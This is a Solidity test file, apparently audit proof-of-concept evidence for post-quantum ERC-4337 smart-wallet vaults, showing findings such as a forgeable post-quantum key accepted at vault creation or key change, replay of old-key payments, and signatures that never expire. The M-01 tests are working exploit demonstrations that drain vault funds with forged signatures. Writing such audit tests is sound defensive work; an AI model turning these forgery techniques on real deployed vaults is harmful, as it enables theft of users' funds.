// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import {BaseAccount} from "account-abstraction/contracts/core/BaseAccount.sol";
import {PackedUserOperation} from "account-abstraction/contracts/interfaces/PackedUserOperation.sol";
import {ISigVerifier} from "InterfaceVerifier/IVerifier.sol";
import {VerifierCodeV2} from "../../script/VerifierCodeV2.sol";
import {Algorithm} from "../../src/v2/Algorithms.sol";
import {Falcon512Adapter, IFalcon8} from "../../src/v2/Falcon512Adapter.sol";
import {PQVaultFactoryV2} from "../../src/v2/PQVaultFactoryV2.sol";
import {PQVaultV2} from "../../src/v2/PQVaultV2.sol";
import {PQVaultTest} from "../utils/PQVaultTest.sol";

/**
 * @notice Evidence for docs/AUDIT_2026-12-29.md. Each test shows how the contracts behave TODAY, so it passes while the
 *         finding is open, and has to be turned around when the finding is fixed.
 * @dev    The real EntryPoint, the real verifiers and real signatures. Nothing here is mocked.
 */
contract AuditPoC is PQVaultTest {
    struct Key {
        Algorithm algorithm;
        bytes32 seed;
        bytes raw;
        bytes expanded;
        bytes32 id;
    }

    PQVaultFactoryV2 private factoryV2;

    function setUp() public override {
        super.setUp();
        address keccakHelper = _make(VerifierCodeV2.helper(vm, "vendor/ETHDILITHIUM/test/f1600_170.hex"));
        address falconCore = _make(VerifierCodeV2.falconCore(vm, _make(VerifierCodeV2.falconHelper(vm))));
        factoryV2 = new PQVaultFactoryV2(
            entryPoint,
            ISigVerifier(_make(VerifierCodeV2.mldsa44(vm, keccakHelper))),
            verifier,
            ISigVerifier(_make(VerifierCodeV2.slhdsa(vm))),
            ISigVerifier(address(new Falcon512Adapter(IFalcon8(falconCore))))
        );
    }

    // --- M-01: the contracts publish a key that they never compared with the one they use ---

    /// The event names the victim's honest key. The vault uses another one, for which anybody can sign.
    function test_M01_creation_publishesAnHonestKeyForAForgeableOne() public {
        Key memory honest = _key(Algorithm.MLDSA65, "honest");
        bytes memory forgeable = _ffi("dishonest-key", "", "");
        bytes32 id = keccak256(forgeable);

        address predicted = factoryV2.predictVault(owner, honest.algorithm, id, honest.raw);
        vm.expectEmit(address(factoryV2));
        emit PQVaultFactoryV2.VaultCreated(predicted, owner, id, honest.algorithm, honest.raw);
        address v = factoryV2.createVault(owner, honest.algorithm, id, honest.raw);
        vm.deal(v, 10 ether);

        // A stolen ECDSA key is enough now. No post-quantum secret is used below.
        PackedUserOperation memory op = _pay(v, 0);
        _signForged(op, forgeable);
        _handle(op);
        assertEq(recipient.balance, 1 ether);
    }

    /// The same through {changeAlgorithm}. The new key's signature is meant to prove that somebody holds the key.
    function test_M01_change_acceptsAForgeableKeyAndPublishesAnHonestOne() public {
        Key memory current = _key(Algorithm.SLHDSA128S, "current");
        Key memory honest = _key(Algorithm.MLDSA65, "honest");
        PQVaultV2 v = _vault(current);
        bytes memory forgeable = _ffi("dishonest-key", "", "");
        bytes32 id = keccak256(forgeable);

        bytes memory proof = _ffi("forge", vm.toString(v.changeHash(Algorithm.MLDSA65, id)), ""); // by nobody
        PackedUserOperation memory op = _op(
            address(v), abi.encodeCall(PQVaultV2.changeAlgorithm, (Algorithm.MLDSA65, honest.raw, forgeable, proof))
        );
        op.accountGasLimits = _pack(3_000_000, 3_000_000);
        _sign(op, current);
        vm.expectEmit(address(v));
        emit PQVaultV2.AlgorithmChanged(Algorithm.SLHDSA128S, Algorithm.MLDSA65, id, honest.raw);
        _handle(op);

        op = _pay(address(v), 0);
        _signForged(op, forgeable);
        _handle(op);
        assertEq(recipient.balance, 1 ether);
    }

    /// For SLH-DSA both forms are the same 32 bytes, so one comparison would do. There is none.
    function test_M01_slhDsa_acceptsTwoDifferentKeysWhereOneIsExpected() public {
        Key memory key = _key(Algorithm.SLHDSA128S, "used");
        assertEq(key.raw, key.expanded);
        address v = factoryV2.createVault(owner, key.algorithm, key.id, bytes.concat(bytes32("not the key")));
        assertEq(PQVaultV2(payable(v)).pqKeyId(), key.id);
    }

    // --- L-01: a change of the key doesn't cancel what the old key has signed ---

    /// Both operations are validated before the first one runs, so the old key's payment follows the change.
    function test_L01_oldKeysPaymentRunsAfterTheChangeInTheSameBundle() public {
        Key memory oldKey = _key(Algorithm.SLHDSA128S, "old");
        Key memory newKey = _key(Algorithm.FALCON512, "new");
        PQVaultV2 v = _vault(oldKey);

        PackedUserOperation[] memory ops = new PackedUserOperation[](2);
        ops[0] = _change(v, oldKey, newKey, 0);
        ops[1] = _pay(address(v), 1 << 64); // another nonce key, signed by the old key
        _sign(ops[1], oldKey);
        vm.prank(bundler, bundler);
        entryPoint.handleOps(ops, beneficiary);

        assertEq(v.pqKeyId(), newKey.id, "changed first");
        assertEq(recipient.balance, 1 ether, "and still paid by the old key");
    }

    /// A payment that was signed and never sent is dead after a change, and alive again after changing back.
    function test_L01_changingBackRevivesAnOldPayment() public {
        Key memory a = _key(Algorithm.SLHDSA128S, "a");
        Key memory b = _key(Algorithm.FALCON512, "b");
        PQVaultV2 v = _vault(a);
        PackedUserOperation memory stale = _pay(address(v), 1 << 64);
        _sign(stale, a);

        _handle(_change(v, a, b, 0));
        vm.prank(bundler, bundler);
        vm.expectRevert();
        entryPoint.handleOps(_ops(stale), beneficiary);

        _handle(_change(v, b, a, 1));
        _handle(stale);
        assertEq(recipient.balance, 1 ether);
    }

    // --- L-02: a signed operation never expires ---

    function test_L02_signedPaymentIsStillValidTenYearsLater() public {
        PackedUserOperation memory op = _signedTransfer(1 ether);
        vm.warp(block.timestamp + 3650 days);
        _handle(op);
        assertEq(recipient.balance, 1 ether);
    }

    // --- L-03: a vault can be created, and paid, for keys that nobody has ---

    function test_L03_creationNeedsNoProofThatTheKeysWork() public {
        address typo = address(uint160(owner) + 1);
        address v1 = factory.createVault(typo, keccak256("no key at all"), new bytes(1952));
        address v2 = factoryV2.createVault(typo, Algorithm.FALCON512, keccak256("no key at all"), new bytes(897));
        vm.deal(v1, 1 ether);
        vm.deal(v2, 1 ether);
        assertEq(v1.balance + v2.balance, 2 ether, "locked for good");
    }

    // --- L-05: the limits of the public ERC-4337 mempool ---

    /// ERC-7562: MAX_USEROP_SIZE is 8,192 bytes and MAX_VERIFICATION_GAS is 500,000.
    function test_L05_sizeAndGasOfValidation() public {
        for (uint8 i; i < 4; ++i) {
            Key memory key = _key(Algorithm(i), "size");
            PQVaultV2 v = _vault(key);
            PackedUserOperation memory op = _pay(address(v), 0);
            _sign(op, key);
            bytes32 hash = entryPoint.getUserOpHash(op);
            vm.cool(address(v));
            vm.cool(address(v.pqVerifier()));
            vm.prank(address(entryPoint));
            uint256 gas = gasleft();
            v.validateUserOp(op, hash, 0);
            gas -= gasleft();
            uint256 size = abi.encode(op).length;
            emit log_named_uint(string.concat("algorithm ", vm.toString(i), ": bytes"), size);
            emit log_named_uint("              validation gas", gas);
            // Only Falcon-512 is inside both limits.
            assertEq(size <= 8192 && gas <= 500_000, Algorithm(i) == Algorithm.FALCON512);
        }
    }

    // --- I-01 to I-03: interfaces that wallets, tokens and apps expect ---

    function test_I01_I02_I03_missingInterfaces() public {
        address[2] memory vaults = [address(vault), address(_vault(_key(Algorithm.SLHDSA128S, "x")))];
        bytes[4] memory calls = [
            abi.encodeWithSignature("isValidSignature(bytes32,bytes)", bytes32(0), ""),
            abi.encodeWithSignature("onERC721Received(address,address,uint256,bytes)", address(0), address(0), 0, ""),
            abi.encodeWithSignature(
                "onERC1155Received(address,address,uint256,uint256,bytes)", address(0), address(0), 0, 0, ""
            ),
            abi.encodeWithSignature("supportsInterface(bytes4)", bytes4(0x01ffc9a7))
        ];
        for (uint256 i; i < 2; ++i) {
            for (uint256 j; j < 4; ++j) {
                (bool ok,) = vaults[i].call(calls[j]);
                assertFalse(ok);
            }
        }
    }

    // --- I-06: the event can come from the execution phase, for an operation that never ran ---

    /// Needs both keys, so it moves no funds by itself. It breaks "emitted once per operation, during validation".
    function test_I06_eventForAnOperationThatNeverRan() public {
        PackedUserOperation memory never = _transfer(5 ether);
        never.nonce = 7 << 64;
        _sign(never);
        bytes32 neverHash = entryPoint.getUserOpHash(never);

        PackedUserOperation memory op =
            _op(address(vault), abi.encodeCall(BaseAccount.validateUserOp, (never, neverHash, 0)));
        op.accountGasLimits = _pack(3_000_000, 3_000_000);
        _sign(op);
        vm.expectEmit(true, true, true, false, address(vault));
        emit PQVaultV2.HybridSignatureVerified(neverHash, pqKey.id, owner, address(0), 0, 0);
        _handle(op);
        assertEq(recipient.balance, 0);
        assertEq(entryPoint.getNonce(address(vault), 7), never.nonce, "its nonce is unused");
    }

    // --- I-07: the factory can't tell its four verifiers apart ---

    function test_I07_factoryAcceptsVerifiersInTheWrongOrder() public {
        ISigVerifier a = factoryV2.verifierOf(Algorithm.MLDSA44);
        ISigVerifier b = factoryV2.verifierOf(Algorithm.SLHDSA128S);
        PQVaultFactoryV2 swapped = new PQVaultFactoryV2(entryPoint, b, verifier, a, verifier);
        assertEq(address(swapped.verifierOf(Algorithm.MLDSA44)), address(b));
    }

    // --- Hypotheses that did NOT hold ---

    /// The EntryPoint also calls the paymaster and the aggregator of an operation. A vault named as either does nothing.
    function test_refuted_vaultAsPaymasterOfAnotherAccount() public {
        Key memory key = _key(Algorithm.SLHDSA128S, "attacker");
        PQVaultV2 attacker = _vault(key);
        PackedUserOperation memory op = _pay(address(attacker), 0);
        op.paymasterAndData = abi.encodePacked(address(vault), uint128(3_000_000), uint128(500_000));
        entryPoint.depositTo{value: 1 ether}(address(vault));
        _sign(op, key);
        uint256 funds = _funds();
        vm.prank(bundler, bundler);
        vm.expectRevert();
        entryPoint.handleOps(_ops(op), beneficiary);
        assertEq(_funds(), funds);
    }

    /// A vault can't reach its own privileged functions through {execute}, even when both keys sign that.
    function test_refuted_changeThroughExecute() public {
        Key memory a = _key(Algorithm.SLHDSA128S, "a");
        Key memory b = _key(Algorithm.FALCON512, "b");
        PQVaultV2 v = _vault(a);
        bytes memory inner = abi.encodeCall(
            PQVaultV2.changeAlgorithm, (b.algorithm, b.raw, b.expanded, _signPq(b, v.changeHash(b.algorithm, b.id)))
        );
        PackedUserOperation memory op = _op(address(v), abi.encodeCall(BaseAccount.execute, (address(v), 0, inner)));
        op.accountGasLimits = _pack(3_000_000, 3_000_000);
        _sign(op, a);
        _handle(op);
        assertEq(v.pqKeyId(), a.id);
    }

    // --- Helpers ---

    function _make(bytes memory initCode) private returns (address deployed) {
        assembly ("memory-safe") {
            deployed := create(0, add(initCode, 32), mload(initCode))
        }
        require(deployed != address(0), "deployment failed");
    }

    function _pq(string memory command, Algorithm algorithm, bytes32 seed, bytes32 hash)
        private
        returns (bytes memory)
    {
        string[] memory cmd = new string[](6);
        (cmd[0], cmd[1], cmd[2]) = ("node", "contracts/test/utils/pq.mjs", command);
        (cmd[3], cmd[4], cmd[5]) = (vm.toString(uint8(algorithm)), vm.toString(seed), vm.toString(hash));
        return vm.ffi(cmd);
    }

    function _key(Algorithm algorithm, string memory name) private returns (Key memory key) {
        key.algorithm = algorithm;
        key.seed = keccak256(bytes(name));
        (key.raw, key.expanded) = abi.decode(_pq("key", algorithm, key.seed, 0), (bytes, bytes));
        key.id = keccak256(key.expanded);
    }

    function _signPq(Key memory key, bytes32 hash) private returns (bytes memory) {
        return _pq("sign", key.algorithm, key.seed, hash);
    }

    function _vault(Key memory key) private returns (PQVaultV2 v) {
        v = PQVaultV2(payable(factoryV2.createVault(owner, key.algorithm, key.id, key.raw)));
        vm.deal(address(v), 10 ether);
    }

    function _pay(address v, uint256 nonce) private view returns (PackedUserOperation memory op) {
        op = _op(v, abi.encodeCall(BaseAccount.execute, (recipient, 1 ether, "")));
        if (nonce != 0) op.nonce = nonce;
    }

    function _change(PQVaultV2 v, Key memory from, Key memory to, uint256 nonce)
        private
        returns (PackedUserOperation memory op)
    {
        bytes memory proof = _signPq(to, v.changeHash(to.algorithm, to.id));
        op = _op(address(v), abi.encodeCall(PQVaultV2.changeAlgorithm, (to.algorithm, to.raw, to.expanded, proof)));
        op.nonce = nonce;
        op.accountGasLimits = _pack(3_000_000, 3_000_000);
        _sign(op, from);
    }

    function _sign(PackedUserOperation memory op, Key memory key) private {
        bytes32 hash = entryPoint.getUserOpHash(op);
        op.signature = abi.encode(_signEcdsa(OWNER_KEY, hash), _signPq(key, hash), key.expanded);
    }

    /// @dev The ECDSA key and two hashes. Nobody holds a secret for the post-quantum half.
    function _signForged(PackedUserOperation memory op, bytes memory forgeable) private {
        bytes32 hash = entryPoint.getUserOpHash(op);
        op.signature = abi.encode(_signEcdsa(OWNER_KEY, hash), _ffi("forge", vm.toString(hash), ""), forgeable);
    }
}
